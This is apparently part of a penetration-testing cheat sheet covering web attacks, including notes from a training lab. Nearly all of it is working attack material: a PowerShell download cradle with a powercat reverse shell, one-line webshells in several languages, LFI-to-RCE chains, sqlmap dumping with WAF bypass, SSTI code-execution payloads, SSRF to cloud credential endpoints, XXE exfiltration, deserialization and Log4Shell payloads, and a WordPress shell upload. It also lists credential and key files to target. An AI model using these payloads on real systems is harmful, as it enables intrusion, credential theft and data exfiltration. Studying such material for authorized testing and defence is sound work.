| `cp /usr/share/powershell-empire/empire/server/data/module_source/management/powercat.ps1 .`                                                                                                                                                     | Kali (attacker)                   | Powercat copy for reverse shell            |
| `python3 -m http.server 80`                                                                                                                                                                                                                      | Kali (attacker)                   | serving powercat.ps1                       |
| `nc -nvlp 4444`                                                                                                                                                                                                                                  | Kali (attacker)                   | listener reverse shell                     |
| `curl -X POST --data 'Archive=git%3BIEX%20(New-Object%20System.Net.Webclient).DownloadString(%22http%3A%2F%2F10.10.10.10%2Fpowercat.ps1%22)%3Bpowercat%20-c%2010.10.10.10%20-p%204444%20-e%20powershell' http://10.10.10.10:8000/archive` | Kali → VM #1                   | download cradle + reverse shell - **Success** |

---


## 11.4 Sinks by language (LFI → RCE)

| Language | Sink reads the file | Sink command execution | Extension |
|---|---|---|---|
| PHP | `include($_GET['file'])`, `require`, `readfile`, `file_get_contents` | `system`, `exec`, `shell_exec`, `passthru`, `popen`, `proc_open`, `eval`, `assert`, `preg_replace /e` | `.php` |
| Java/JSP | `RequestDispatcher.include`, `new FileInputStream`, `getResourceAsStream` | `Runtime.exec`, `ProcessBuilder`, `ScriptEngine.eval` | `.jsp`, `.jspx` |
| ASP Classic | `Server.Execute`, `FileSystemObject.OpenTextFile` | `WScript.Shell.Run`, `Shell.Application` | `.asp` |
| ASP.NET | `Response.WriteFile`, `File.ReadAllText` | `Process.Start`, `Assembly.Load` | `.aspx`, `.ashx`, `.asmx` |
| Node.js | `fs.readFile`, `res.sendFile`, `require` | `child_process.exec/spawn`, `eval`, `Function` | `.js` |
| Python | `open()`, `flask.send_file` | `os.system`, `subprocess`, `eval`, `pickle.loads` | `.py` |
| Perl | `open(FH, $file)`, `require` | `system`, backticks, `eval` | `.pl`, `.cgi` |
| Ruby | `File.read`, `ERB` | `system`, backticks, `eval` | `.rb`, `.erb` |

```php
// PHP - Vulnerable Code Sample and Equivalent Payload
include($_GET['file']);                       // LFI
system($_GET['cmd']);                          // RCE
<?php echo system($_GET['cmd']); ?>            // One-line webshell
```

```java
// JSP — read the file and execute the command
<jsp:include page="<%= request.getParameter("file") %>" />
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```

```aspx
<%-- ASP.NET — Minimal Webshell --%>
<%@ Page Language="C#" %>
<% System.Diagnostics.Process.Start("cmd.exe","/c " + Request["cmd"]); %>
```

```javascript
// Node.js
const fs = require('fs');
app.get('/f', (req,res) => res.send(fs.readFileSync(req.query.f,'utf8')));
require('child_process').exec(req.query.cmd, (e,o)=>res.send(o));
```

```python
# Python / Flask
@app.route('/f')
def f(): return open(request.args['f']).read()
@app.route('/c')
def c(): return os.popen(request.args['cmd']).read()
```

## 11.5 PHP Wrappers

```text
php://filter/convert.base64-encode/resource=index.php Read source
php://filter/convert.base64-decode/resource=shell.php Filter bypass
php://input POST body as code
data://text/plain,<?php system($_GET['c']);?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
expect://id requires extension
zip://shell.jpg%23payload.php Uploaded ZIP file
phar://upload.jpg/payload.php PHAR archive
compress.zlib://file.gz
```

```bash
# Reading source with filter
curl "http://$IP/index.php?page=php://filter/convert.base64-encode/resource=config.php" | base64 -d

# Run the code with data://
curl "http://$IP/index.php?page=data://text/plain,<?php system(\$_GET['c']);?>&c=id"

# Run the code with php://input
curl -X POST "http://$IP/index.php?page=php://input&c=id" -d '<?php system($_GET["c"]); ?>'

# Generation of filter chain for RCE without file upload
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]);?>'
# Then put the output in the page parameter (requires enough allowed length)
```

## 11.6 Chain LFI → RCE

```text
1. Log Poisoning
   - Injection in User-Agent: <?php system($_GET['c']); ?>
   - call: /var/log/apache2/access.log, /var/log/nginx/access.log, /var/log/httpd/access_log
   - On Windows: C:\xampp\apache\logs\access.log, C:\inetpub\logs\LogFiles\

2. /proc/self/environ
   - Injection in User-Agent and read /proc/self/environ

3. Session File
   - Write value in Session (for example username) and read /var/lib/php/sessions/sess_<PHPSESSID>
   - Paths: /var/lib/php/sessions/, /tmp/sess_, /var/lib/php5/sess_

4. SSH Auth Log
   - ssh "<?php system($_GET['c']);?>"@$IP and read /var/log/auth.log

5. php://filter chain
   - Convert LFI to RCE without writing files (PHP ≥ 7)

6. pearcmd.php
   - ?file=/usr/local/lib/php/pearcmd.php&+config-create+/<?=system($_GET[0])?>+/tmp/shell.php

7. Temporary email/file
   - /var/mail/$USER, /var/spool/mail/$USER, /tmp/upload*
```

```bash
# Target files for LFI (Linux)
/etc/passwd
/etc/shadow
/etc/hosts
/etc/ssh/sshd_config
/home/*/.ssh/id_rsa
/home/*/.bash_history
/var/www/html/config.php
/proc/self/environ
/proc/self/cmdline
/proc/self/fd/0..20

# Windows
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\Windows\repair\SAM
C:\inetpub\wwwroot\web.config
C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

**Test Method:** First confirm with `../../../../etc/passwd`, then read the source with `php://filter` to understand the filters; Finally, choose one of the chains above based on access (log, session, upload).

## 11.7 SQLMap Cheat Sheet

---

### 11.7.1 Basic concepts

| The flag | Application |
|------|--------|
| `u-` | Target URL |
| `p-` | The parameter to be tested |
| `--data` | POST data |
| `--batch` | Automatic answer to all questions |
| `--random-agent` | Random User-Agent |
| `--proxy` | Use a proxy |
| `--dbs` | Display databases |
| `--tables` | Display the tables of a database |
| `--columns` | Display the columns of a table |
| `--dump` | Full data output |
| `D-` | Database selection |
| `T-` | Select table |
| `C-` | Column selection |

---

### 11.7.2 Initial identification

```bash
# Quick check — is it injectable?
sqlmap -u "http://target.com/page.php?id=1" --batch

# Full scan with all techniques tested
sqlmap -u "http://target.com/page.php?id=1" --batch --level=5 --risk=3

# If the parameter is in POST
sqlmap -u "http://target.com/login.php" --data="user=admin&pass=123" -p user --batch

# If you have to give a cookie (login is required)
sqlmap -u "http://target.com/page.php?id=1" --cookie="PHPSESSID=abc123" --batch

# Proxy (Burp or Tunnel)
sqlmap -u "http://target.com/page.php?id=1" --proxy="http://127.0.0.1:8080" --batch
```

---

### 11.7.3 Getting databases

```bash
# List of all databases
sqlmap -u "http://target.com/page.php?id=1" --dbs --batch

# After finding the database - see its tables
sqlmap -u "http://target.com/page.php?id=1" -D database_name --tables --batch

# Columns of a particular table
sqlmap -u "http://target.com/page.php?id=1" -D database_name -T table_name --columns --batch

# Full table dump
sqlmap -u "http://target.com/page.php?id=1" -D database_name -T table_name --dump --batch

# Only specific columns
sqlmap -u "http://target.com/page.php?id=1" -D db -T users -C "username,password" --dump --batch
```

---

### 11.7.4 Injection techniques

```bash
# Boolean blind only (slow but sure)
sqlmap -u "http://target.com/page.php?id=1" --technique=B --batch

# Error-based only (fast)
sqlmap -u "http://target.com/page.php?id=1" --technique=E --batch

# UNION query only (fastest)
sqlmap -u "http://target.com/page.php?id=1" --technique=U --batch

# Time-based only (last resort)
sqlmap -u "http://target.com/page.php?id=1" --technique=T --batch

# All techniques except Time-based
sqlmap -u "http://target.com/page.php?id=1" --technique=BEUS --batch
```

| Code | Technique |
|----|-------|
| B | Boolean-based blind |
| E | Error-based |
| U | UNION query |
| S | Stacked queries |
| T | Time-based blind |

---

### 11.7.5 Getting shell and accessing the system

```bash
# Try to get SQL shell (manual query)
sqlmap -u "http://target.com/page.php?id=1" --sql-shell --batch

# OS shell (only with stacked queries or outfile)
sqlmap -u "http://target.com/page.php?id=1" --os-shell --batch

# File upload (e.g. webshell)
sqlmap -u "http://target.com/page.php?id=1" --file-write="/tmp/shell.php" --file-dest="/var/www/html/shell.php"
```

---

### 11.7.6 Bypass WAF and protections

```bash
# Random User-Agent
sqlmap -u "..." --random-agent --batch

# Add delay to avoid exposure
sqlmap -u "..." --delay=0.5 --batch

# Tamper scripts (bypassing the filter)
sqlmap -u "..." --tamper=space2comment --batch

# Tamper combination for stubborn WAF
sqlmap -u "..." --tamper=between,space2comment,randomcase --batch
```

**Mostly used tampers:**

| Tamper | Application |
|-------|--------|
| `space2comment` | `/* */` replace space |
| `between` | `BETWEEN` replaces `>` |
| `randomcase` | Random upper/lowercase letters |
| `charencode` | Full URL encoding |
| `base64encode` | Base64 encode |
| `percentage` | `%` before each character |

---

### 11.7.7 Authentication (Auth)

```bash
# Basic Auth
sqlmap -u "http://target.com/page.php?id=1" --auth-type=basic --auth-cred="admin:pass" --batch

# Cookie from file (copy-paste from Burp)
sqlmap -u "http://target.com/page.php?id=1" --cookie="session=abc123; token=xyz" --batch

# Custom header
sqlmap -u "..." --headers="X-Forwarded-For: 127.0.0.1\nAuthorization: Bearer xxx" --batch
```

---

### 11.7.8 Increase speed and performance

```bash
# Increase thread (for UNION query)
sqlmap -u "..." --threads=10 --batch

# Ignore problematic columns
sqlmap -u "..." --dump --batch --ignore-code=404

# Continuing from where it left off
sqlmap -u "..." --dump --batch --flush-session --fresh-queries
# Or vice versa — using the previous cache
sqlmap -u "..." --dump --batch  # Automatically uses cache
```

---

### 11.7.9 Real examples

```bash
# EXAMPLE 1: Simple SQLi — dump the entire database
sqlmap -u "http://site.com/product.php?id=1" --dbs --batch
sqlmap -u "http://site.com/product.php?id=1" -D shop -T users --dump --batch

# EXAMPLE 2: POST login form
sqlmap -u "http://site.com/login.php" \
  --data="username=admin&password=123" \
  -p username \
  --dbs --batch

# EXAMPLE 3: Goal inside the tunnel (Ligolo/Chisel)
sqlmap -u "http://10.10.10.12/blog/category.php?id=2" --dbs --batch

# EXAMPLE 4: JSON body
sqlmap -u "http://site.com/api/user" \
  --data='{"id":1}' \
  --header="Content-Type: application/json" \
  --batch

# EXAMPLE 5: URL with many parameters - test only one
sqlmap -u "http://site.com/page.php?a=1&b=2&c=3" -p a --dbs --batch

# EXAMPLE 6: Dump a specific column with a condition
sqlmap -u "http://site.com/page.php?id=1" \
  -D db -T users -C username,password \
  --dump --batch
```

---

### 11.7.10 Common errors and solutions

| Error | The reason | The solution |
|-----|------|--------|
| `Connection refused` | Interrupted tunnel or wrong proxychains | Hit directly without proxychains |
| `target URL is not stable` | The response page changes | Add `--text-only` or `--no-cast` |
| `WAF/IPS detected` | The firewall is blocking | `--tamper=between,space2comment --delay=1` |
| `no injectable parameter` | The parameter is not injectable | `--level=5 --risk=3` level up |
| Slow in Time-based | This technique is inherently slow | `--threads=10` or just `--technique=EU` |

---

### 11.7.11 Golden keys that you will always remember

```bash
# Standard scan (works 80% of the time)
sqlmap -u "URL" --batch --dbs

# If it doesn't work → raise the level
sqlmap -u "URL" --batch --level=3 --risk=2 --dbs

# If it doesn't answer again → only Error + UNION
sqlmap -u "URL" --batch --technique=EU --dbs

# Need to speed → raise the thread
sqlmap -u "URL" --batch --threads=10 --dbs

# It has WAF → Tamper
sqlmap -u "URL" --batch --tamper=space2comment,randomcase --delay=0.5 --dbs
```

---

For Dante now:

```bash
# dump database flag
sqlmap -u "http://10.10.10.12/blog/category.php?id=2" -D flag --tables --batch

# Crack the hash of user and user2 with hashcat
echo "442179ad1de9c25593cabf625c0badb7" > /tmp/hashes.txt
echo "d6501933a2e0ea1f87473051417f" >> /tmp/hashes.txt
hashcat -m 0 /tmp/hashes.txt /usr/share/wordlists/rockyou.txt --force --show
```


## 11.8 SSTI — Server-Side Template Injection

```text
# Diagnosis: Inject input in math format; If it becomes 49 → SSTI
{{7*7}}    ${7*7}    #{7*7}    <%= 7*7 %>    {7*7}    @(7*7)
```

| Engine | Payload detection | RCE |
|---|---|---|
| Jinja2 (Python) | `{{7*7}}` → 49 | `{{ cycler.__init__.__globals__.os.popen('id').read() }}` |
| Twig (PHP) | `{{7*7}}` → 49 | `{{["id"]\|filter("system")}}` |
| Freemarker (Java) | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity (Java) | `#set($x=7*7)$x` | `#set($e="e")$e.getClass().forName("java.lang.Runtime")...` |
| Smarty (PHP) | `{7*7}` | `{system('id')}` |
| ERB (Ruby) | `<%= 7*7 %>` | `<%= system('id') %>` |
| Thymeleaf (Java) | `${7*7}` | `${T(java.lang.Runtime).getRuntime().exec('id')}` |
| Handlebars (Node) | `{{7*7}}` | `{{#with "s" as \|string\|}}{{#with "e"}}{{...}}}}` |
| Razor (.NET) | `@(7*7)` | `@System.Diagnostics.Process.Start("cmd.exe","/c whoami")` |

```bash
# Automatic tool
tplmap -u "http://$IP/?name=*" --os-cmd id
# Manual testing of Jinja2 with blocking filters
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0] }}
# SSTI → RCE with bypass filter (Jinja2)
{{ (namespace.__init__.__globals__.os.popen('id').read()) }}
```

**Note:** Do not confuse output 49 with the actual `49`; If the `{{7*7}}` input returns exactly, it means that the engine will not render it. Send invalid phrase (`{{7*'7'}}` → `7777777` in Jinja2) to verify.

## 11.9 SSRF — Server-Side Request Forgery

```bash
# 1. Basic testing with a Listener
python3 -m http.server 8000
curl "http://$IP/fetch?url=http://$LHOST:8000/ssrf"

# 2. Access to internal services
url=http://127.0.0.1:6379/
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
url=http://metadata.google.internal/computeMetadata/v1/  (Header: Metadata-Flavor: Google)
url=http://169.254.169.254/metadata/instance?api-version=2021-02-01  (Header: Metadata: true)

# 3. Alternative protocols
file:///etc/passwd
gopher://127.0.0.1:6379/_INFO%0d%0a
dict://127.0.0.1:11211/stat
```

```text
# Bypass simple SSRF filters
http://127.0.0.1@evil.com/ (user-oriented)
https://127.0.0.1:443 → with Host: internal
```

| Purpose | Useful path |
|---|---|
| AWS IMDSv1 | `/latest/meta-data/iam/security-credentials/<role>` |
| AWS IMDSv2 | Need `PUT /latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds` header |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` |
| Azure | `http://169.254.169.254/metadata/identity/oauth2/token?resource=...` |
| Docker | `http://127.0.0.1:2375/containers/json` |
| K8s | `https://kubernetes.default.svc/api` with SA token |
| Redis | `gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall...` |
| Elasticsearch | `http://127.0.0.1:9200/_search` |

## 11.10 XXE — XML External Entity

```xml
<!-- Classic: read file -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>

<!-- SSRF -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://$LHOST:8000/xxe">]>

<!-- OOB exfil with external DTD (when no output is returned) -->
<!-- attack.dtd -->
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://$LHOST:8000/?d=%file;'>">
%eval;
%exfil;
<!-- payload -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://$LHOST:8000/attack.dtd"> %xxe;]>
<foo>test</foo>

<!-- Blind XXE with error-based -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % error "<!ENTITY &#x25; exfil SYSTEM 'file:///nonexistent/%file;'>">
```

```bash
# Automatic test
nuclei -u http://$IP -t http/xxe/
# JSON to XML conversion in APIs that accept both
curl -X POST http://$IP/api -H 'Content-Type: application/xml' --data-binary @xxe.xml
```

## 11.11 Deserialization — PHP / Java / .NET / Python / Node

```text
# PHP ( unserialize )
O:4:"User":2:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;}
# ready gadget chain: phpggc
phpggc Laravel/RCE1 system id -b
phpggc Monolog/RCE1 system 'id' -o payload.bin

# Java ( ObjectInputStream ) — ysoserial
java -jar ysoserial.jar CommonsCollections6 'id' > payload.bin
# New versions: ysoserial-all, JYaml, Groovy
# .NET — ysoserial.net
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "whoami" -o base64

# Python pickle
python3 -c "import pickle,os,base64;print(base64.b64encode(pickle.dumps(...)))"
# Node.js
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(e,o){console.log(o)})}()"}
```

| Language | Traffic sign | Tools |
|---|---|---|
| PHP | `O:`, `a:`, `s:` in Cookie/Parameter | phpggc, PHPGGC chain |
| Java | `rO0AB` (Base64), `aced0005` (Hex) in Cookie/ViewState | ysoserial, JNDI-Exploit-Kit |
| .NET | `ViewState`, `__VIEWSTATE`, `AAEAAAD` | ysoserial.net |
| Python | `gASV` (Base64 pickle) | pickle, django-unsign |
| Node | `_$$ND_FUNC$$_` | node-serialize |

```bash
# JNDI / Log4Shell
${jndi:ldap://$LHOST:1389/a}
# Implementation of LDAP server
java -jar JNDIExploit-Kit.jar -i $LHOST
```

## 11.12 JWT / OAuth / SAML

```bash
# 1. Token analysis
jwt_tool <TOKEN>
jwt_tool <TOKEN> -T      # Interactive tamper
jwt_tool <TOKEN> -C -d wordlist.txt   # HMAC crack
hashcat -m 16500 jwt.txt rockyou.txt

# 2. alg:none
python3 jwt_tool.py <TOKEN> -X a
# 3. HS256 with public key RS256 (Key Confusion)
python3 jwt_tool.py <TOKEN> -X k -pk public.pem
# 4. jku / kid injection
{"alg":"RS256","jku":"http://$LHOST:8000/jwks.json","kid":"../../../../dev/null"}
# 5. Claim tampering
{"sub":"admin","role":"admin","is_admin":true,"exp":9999999999}
```

```text
# JWT checklist
□ Is the algorithm checked? (alg:none / HS-RS confusion)
□ Is the signature really being validated? (change one byte → 401)
□ Is kid/jku/x5u controlled? (Path Traversal / SSRF / Key Injection)
□ Expiration of exp and nbf is checked?
□ Can role claims be changed? (Mass Assignment)
□ Is the token exposed in the URL/Referer?
```

```text
# OAuth / OIDC
- redirect_uri: open → code theft (open redirect, path traversal, subdomain)
- response_type=token → Implicit flow and leak in Referer
- State does not exist → CSRF on callback
- Upgrade scope: scope=admin / openid profile email admin
- PKCE downgrade: remove code_challenge
- Token leakage in Fragment/Referrer/Log
# SAML
- Signature Wrapping (XSW): Assertion change without breaking the signature
- XML Signature: XXE in SAMLRequest
- Comment truncation: admin<!---->@corp.com
- Tools: SAML Raider (Burp), saml-tool
```

## 11.13 Request Smuggling / Cache Poisoning / Host Header

```text
# CL.TE
POST / HTTP/1.1
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
# TE.CL
POST / HTTP/1.1
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

# TE.TE (obfuscation)
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked\r\nTransfer-Encoding: identity
```

```bash
# tools
python3 smuggler.py -u https://$IP/
# Cache poisoning
curl -H 'X-Forwarded-Host: evil.com' https://$IP/
curl -H 'X-Host: evil.com' https://$IP/
curl -H 'X-Forwarded-Scheme: http' https://$IP/
# Cache deception
curl https://$IP/account/profile.css
curl https://$IP/account/profile%00.css
# Host header
curl -H 'Host: evil.com' http://$IP/reset
curl -H 'Host: localhost' http://$IP/admin
```

| Class | Sign | Test |
|---|---|---|
| Web Cache Poisoning | The cached response includes header reflection | `X-Forwarded-Host`, `X-Host`, `X-Original-URL` |
| Cache Deception | CSS/JS path is cached for sensitive page | `/profile/x.css`, `/profile;.css` |
| Host Header Injection | Password reset link with attacker's domain | Change `Host` in reset request |
| Smuggling | The next answer belongs to another user | CL.TE/TE.CL/TE.TE with Burp Turbo Intruder |

## 11.14 CORS / CSRF / Clickjacking / postMessage

```html
<!-- CORS Test: Reflexive Origin + Credentials -->
Origin: https://evil.com
→ Access-Control-Allow-Origin: https://evil.com
→ Access-Control-Allow-Credentials: true

<!-- null origin -->
Origin: null
<!-- Verified subdomain -->
Origin: https://anything.corp.com

<!-- CSRF PoC -->
<form action="https://target/change-email" method="POST">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>

<!-- Clickjacking -->
<iframe src="https://target/admin" style="opacity:0.1"></iframe>
```

```text
# checklist
□ CORS: Reflexive Origin? null? wildcard subdomain? credentials=true?
□ CSRF: per-request token? SameSite? Is Origin/Referer checked?
□ Clickjacking: X-Frame-Options / CSP frame-ancestors?
□ postMessage: targetOrigin='*' and not checking the origin in the listener?
```

## 11.15 Prototype Pollution / DOM Clobbering

```javascript
// Prototype Pollution (Client-side)
?__proto__[isAdmin]=true
?constructor[prototype][isAdmin]=true
// Vulnerable libraries: lodash.merge < 4.17.21, jQuery.extend(true, ...)
// Server (Node)
{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/environ"}}
// DOM Clobbering
<a id="config" href="https://evil.com"></a>
<form id="csrf"><input name="token" value="x"></form>
// XSS via DOM sink
location.hash → innerHTML / document.write / eval / setTimeout(string)
```

```bash
# Detect sinks in JS
katana -u https://$IP -jc -d 3 | grep -E '\.js$' | xargs -I{} sh -c 'curl -s {} | grep -nE "innerHTML|eval\(|document\.write|postMessage|location\.hash"'
```

## 11.16 GraphQL / API / BOLA

```bash
# Endpoint discovery
/graphql /api/graphql /v1/graphql /graphiql /altair

# Introspection
curl -s -X POST http://$IP/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name,fields{name}}}}"}'

# tools
graphql-cop -t http://$IP/graphql
clairvoyance -o schema.json -u http://$IP/graphql

# IDOR/BOLA test in REST
GET /api/v1/users/1001 → 200
GET /api/v1/users/1002 → 200 (no authorization)
# Mass Assignment
PATCH /api/v1/users/me {"role":"admin","is_staff":true,"balance":999999}
# Bypass route authentication
/api/admin → 403
/api/admin/ → 200
/api/./admin → 200
/api/%2e/admin → 200
/api/v1/admin → 200
```

| API vulnerability | Test |
|---|---|
| BOLA/IDOR | Change horizontal/vertical ID, guessable UUID |
| BFLA | Calling the admin method with a normal user token |
| Mass Assignment | Adding sensitive fields to the body |
| Excessive Data Exposure | The answer includes hidden fields (password_hash) |
| Rate Limit | Spam OTP/Login without 429 |
| JWT | The previous section |

## 11.17 WebSocket and Race Condition

```bash
# WebSocket: Origin checking and unauthorized messages
websocat ws://$IP/ws
# Sensitive messages: {"action":"getFlag"}, no session check
# Race Condition: Sending requests in parallel
seq 1 50 | xargs -P 50 -I{} curl -s -X POST http://$IP/redeem -d 'code=GIFT' &
# Tool: Burp Turbo Intruder (race-single-packet-attack.py), race-the-web
```

## 11.18 Authentication, session and access

```text
□ Default creds: admin/admin, admin/password, root/root, tomcat/s3cret, guest/guest
□ User Enumeration: Difference between message/response time in login and password reset
□ Password Reset Poisoning: Host Header in the reset link
□ Reset Token: short/predictable/no expiration/reusable
□ MFA Bypass: parameter removal, direct response to second step, reusable code
□ Session Fixation: The cookie is set before login
□ Cookie: HttpOnly/Secure/SameSite
□ Logout: Is the server-side token invalid?
□ Privilege Escalation: role change in JWT/cookie/parameter
```

## 11.19 Technology oriented checklist

| Technology | Quick start points |
|---|---|
| WordPress | `wpscan --url --enumerate ap,at,u`, `xmlrpc.php`, plugin CVEs, `wp-config.php` |
| Joomla | `joomscan`, `/administrator`, `configuration.php~` |
| Drupal | `/CHANGELOG.txt`, `Drupalgeddon2/3`, `/user/register` |
| Laravel | `/.env`, `APP_KEY` → deserialization, `/telescope`, `/horizon` |
| Django | `/admin`, `DEBUG=True` → traceback, `SECRET_KEY` leak → session forgery |
| Flask | `werkzeug` debug console (`/console`) → RCE |
| Spring Boot | `/actuator/env`, `/actuator/heapdump`, `/jolokia`, Spring4Shell |
| ASP.NET | `__VIEWSTATE`, `Telerik`, `machineKey` leak, `elmah.axd` |
| Tomcat | `/manager/html`, `host-manager`, AJP Ghostcat |
| Node/Express | Prototype Pollution, `/.git/`, `package.json` leak |
| Rails | `/rails/info/properties`, Mass Assignment, `secret_key_base` |
| PHP | `phpinfo()`, wrappers, `disable_functions` bypass |
| Java | `/WEB-INF/web.xml`, `META-INF/`, deserialization, JNDI |
| Nginx | `X-Accel-Redirect`, alias traversal, `merge_slashes off` |
| Apache | `.htaccess` upload, `mod_cgi`, CVE-2021-41773/42013 |
| IIS | `web.config`, `.asp/.aspx`, shortname (8.3), WebDAV |

## 11.20 Automation and Wordlist

```bash
# Route and parameter discovery
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,204,301,302,307,401,403 -fs 0
arjun -u http://$IP/api/endpoint -m GET,POST
katana -u http://$IP -jc -d 3 -o crawl.txt

# Vulnerability scanning
nuclei -u http://$IP -severity critical,high,medium -o nuclei.txt
nuclei -l urls.txt -t http/exposures/ -t http/cves/ -t http/misconfiguration/

# Injection test
sqlmap -r req.txt --batch --level 5 --risk 3 --tamper=space2comment
commix -u "http://$IP/ping?ip=127.0.0.1" --batch
```

**The golden rule of the web:** Test each parameter separately; Any unexpected response (length, status code, time, header) is a clue. Before Exploit, record the normal behavior so that the change can be proven.

## 11.21 WordPress Deep Dive

```bash
# Identification and counting
wpscan --url http://$IP --enumerate vp,vt,tt,cb,dbe,u --api-token $WPSCAN_TOKEN
wpscan --url http://$IP --enumerate u --passwords rockyou.txt

# Version and sensitive files
curl -s http://$IP/readme.html | grep -i version
curl -s http://$IP/wp-json/wp/v2/users        # Disclosure of users
curl -s http://$IP/?rest_route=/wp/v2/users
curl -s http://$IP/wp-config.php.bak
curl -s http://$IP/.wp-config.php.swp
curl -s http://$IP/wp-content/debug.log
```

```bash
# XML-RPC — bruteforce with amplification (system.multicall)
curl -s -X POST http://$IP/xmlrpc.php -d '
<?xml version="1.0"?>
<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
<value><struct>
<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
<member><name>params</name><value><array><data>
<value><string>admin</string></value><value><string>password1</string></value>
</data></array></value></member>
</struct></value>
<value><struct>
<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
<member><name>params</name><value><array><data>
<value><string>admin</string></value><value><string>password2</string></value>
</data></array></value></member>
</struct></value>
</data></array></value></param></params></methodCall>'

# Pingback SSRF / Port Scan
curl -s -X POST http://$IP/xmlrpc.php -d '
<?xml version="1.0"?>
<methodCall><methodName>pingback.ping</methodName><params>
<param><value><string>http://$LHOST:8000/</string></value></param>
<param><value><string>http://$IP/?p=1</string></value></param>
</params></methodCall>'
```

```text
# Common infiltration routes
□ Weak admin creds → login → Appearance → Theme Editor → PHP shell
□ Vulnerable plugin (old version) → PHP file → RCE
□ Upload in Contact Form / WP File Manager → Webshell
□ SQLi in Plugin (e.g. WP Statistics) → dump wp_users
□ LFI in Theme → Reading wp-config.php → DB creds
□ REST API: /wp-json/wp/v2/users → user enum
□ XML-RPC: brute-force + pingback SSRF
□ Adding a new admin through XSS in the panel (CSRF token on the page)
□ Secret in wp-config.php → DB access → Change admin hash
```

```bash
# After admin access for shell (only within the authorized range)
# Method 1: Edit Template (Theme Editor)
# Method 2: Upload Plugin ZIP containing shell.php
zip -r evil.zip shell.php
curl -u admin:pass -F 'pluginzip=@evil.zip' http://$IP/wp-admin/plugin-install.php?tab=upload
# Method 3: Injection in functions.php
echo '<?php system($_GET["c"]); ?>' >> /var/www/html/wp-content/themes/twentytwentyfour/functions.php
```

## 11.22 SPA analysis and endpoint extraction from JavaScript

In modern apps (Vue/React/Angular), the API map is hidden inside JS files — not in HTML, not in robots.txt.

```bash
# 1. List of JS files from index.html
curl -s http://$IP/ | grep -o 'src="[^"]*\.js"' | cut -d'"' -f2
curl -s http://$IP/ | grep -o 'href="[^"]*"' | cut -d'"' -f2 | grep -E 'assets|\.js'

# 2. Download the main file and extract the paths
curl -s http://$IP/assets/index-XXXX.js -o index.js
grep -oE '"/api[^"]*"' index.js | sort -u
grep -oE "'/api[^']*'" index.js | sort -u
grep -oE 'baseURL[^,]*' index.js | head -5

# 3. on all JS files (when chunks are separate)
curl -s http://$IP/ | grep -o 'src="[^"]*\.js"' | cut -d'"' -f2 | while read f; do
  echo "=== $f ==="
  curl -s "http://$IP$f" | grep -oE '"/api[^"]*"' | sort -u
done | tee endpoints.txt

# 4. Search for hidden paths and keys
grep -oE '"/(admin|internal|debug|v2)[^"]*"' index.js | sort -u
grep -iE 'secret|apiKey|api_key|token|password' index.js | head -20
```

| Let's see | Meaning | After that |
|---|---|---|
| `baseURL:"/api/v1"` | API version | The test route was determined |
| `/api/v1/auth/register` | Open registration | Create a test account |
| `/api/v1/auth/refresh` | Token cycle | Go to API Token Abuse section |
| Endpoints that are not in Swagger | Hidden attack surface | Test priority |
| `"secret"`, `"apiKey"` in JS | Client side key | Direct service test |

**Note:** Download the chunk files (such as `index-CCQbkNET.js`) separately; Most sensitive paths are in secondary chunks and not in the main bundle.

## 11.23 Discover API documentation (Swagger/OpenAPI/GraphQL)

```bash
for p in /swagger.json /api/swagger.json /openapi.json /api/openapi.json \
         /swagger /swagger-ui.html /swagger-ui/ /redoc /api/docs /docs /v3/api-docs; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://$IP$p")
  [ "$code" = "200" ] && echo "FOUND $code  http://$IP$p"
done

# Extract all endpoints from OpenAPI
curl -s http://$IP/openapi.json -o openapi.json
jq -r '.paths | keys[]' openapi.json

# Parameters and schema of each route
jq -r '.paths | to_entries[] | "\(.key) -> \(.value | keys | join(","))"' openapi.json

# Defined authentication
jq '.components.securitySchemes' openapi.json

# GraphQL
curl -s -X POST http://$IP/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{queryType{fields{name}}}}"}'
```

**Value:** Every endpoint in OpenAPI is a test target — especially routes with `{id}` for IDOR/BOLA and routes `admin`/`internal`.

## 11.24 Content-Type as SSTI signal

```bash
curl -s -i http://$IP/api/v1/resource -H "Authorization: Bearer $TOKEN" | head -20
```

